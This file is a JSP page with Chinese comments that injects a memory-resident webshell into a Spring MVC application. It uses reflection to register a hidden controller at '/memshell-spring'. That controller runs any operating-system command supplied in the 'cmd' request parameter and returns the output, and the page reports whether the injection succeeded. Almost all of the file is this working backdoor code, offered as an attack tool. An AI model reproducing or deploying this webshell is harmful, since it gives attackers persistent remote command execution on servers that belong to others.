<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.lang.reflect.*" %>
<%@ page import="java.io.*" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%!
    // ============ 恶意 Controller（SpringMVC 内存马） ============
    // 通过动态注册 HandlerMapping 注入恶意 Controller
    public class InjectController {
        public InjectController() {}

        // 方法签名必须符合 Controller 规范（可带 HttpServletRequest）
        public String exec(HttpServletRequest req, HttpServletResponse resp) throws Exception {
            String cmd = req.getParameter("cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuffer sb = new StringBuffer();
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append("\n");
                return "<pre>" + sb.toString() + "</pre>";
            }
            return "spring memshell alive";
        }
    }
%>
<%
    // ============ SpringMVC Controller 内存马注入 ============
    // 前提：该 web 应用是 Spring Boot / SpringMVC 项目
    // 思路：拿到 WebApplicationContext → 获取 RequestMappingHandlerMapping → 注册恶意 Controller + handler 方法
    try {
        // 1. 从 request 拿 WebApplicationContext
        org.springframework.web.context.WebApplicationContext ctx =
            org.springframework.web.context.support.WebApplicationContextUtils
                .getRequiredWebApplicationContext(request.getServletContext());

        // 2. 拿 RequestMappingHandlerMapping
        org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping mapping =
            ctx.getBean(org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping.class);

        // 3. 反射注册方法
        InjectController controller = new InjectController();
        Method method = InjectController.class.getMethod("exec",
            javax.servlet.http.HttpServletRequest.class,
            javax.servlet.http.HttpServletResponse.class);

        org.springframework.web.servlet.mvc.method.RequestMappingInfo.BuilderConfiguration config =
            new org.springframework.web.servlet.mvc.method.RequestMappingInfo.BuilderConfiguration();
        config.setPatternParser(new org.springframework.web.util.pattern.PathPatternParser());

        org.springframework.web.servlet.mvc.method.RequestMappingInfo info =
            org.springframework.web.servlet.mvc.method.RequestMappingInfo.paths("/memshell-spring")
                .options(config)
                .build();

        mapping.registerMapping(info, controller, method);

        out.print("✅ SpringMVC Controller 内存马注入成功！<br>");
        out.print("触发路径: <b>/memshell-spring?cmd=whoami</b>");
    } catch (Throwable t) {
        out.print("❌ 注入失败（当前可能不是 Spring 项目）: " + t.getMessage());
        t.printStackTrace(new PrintWriter(out));
    }
%>
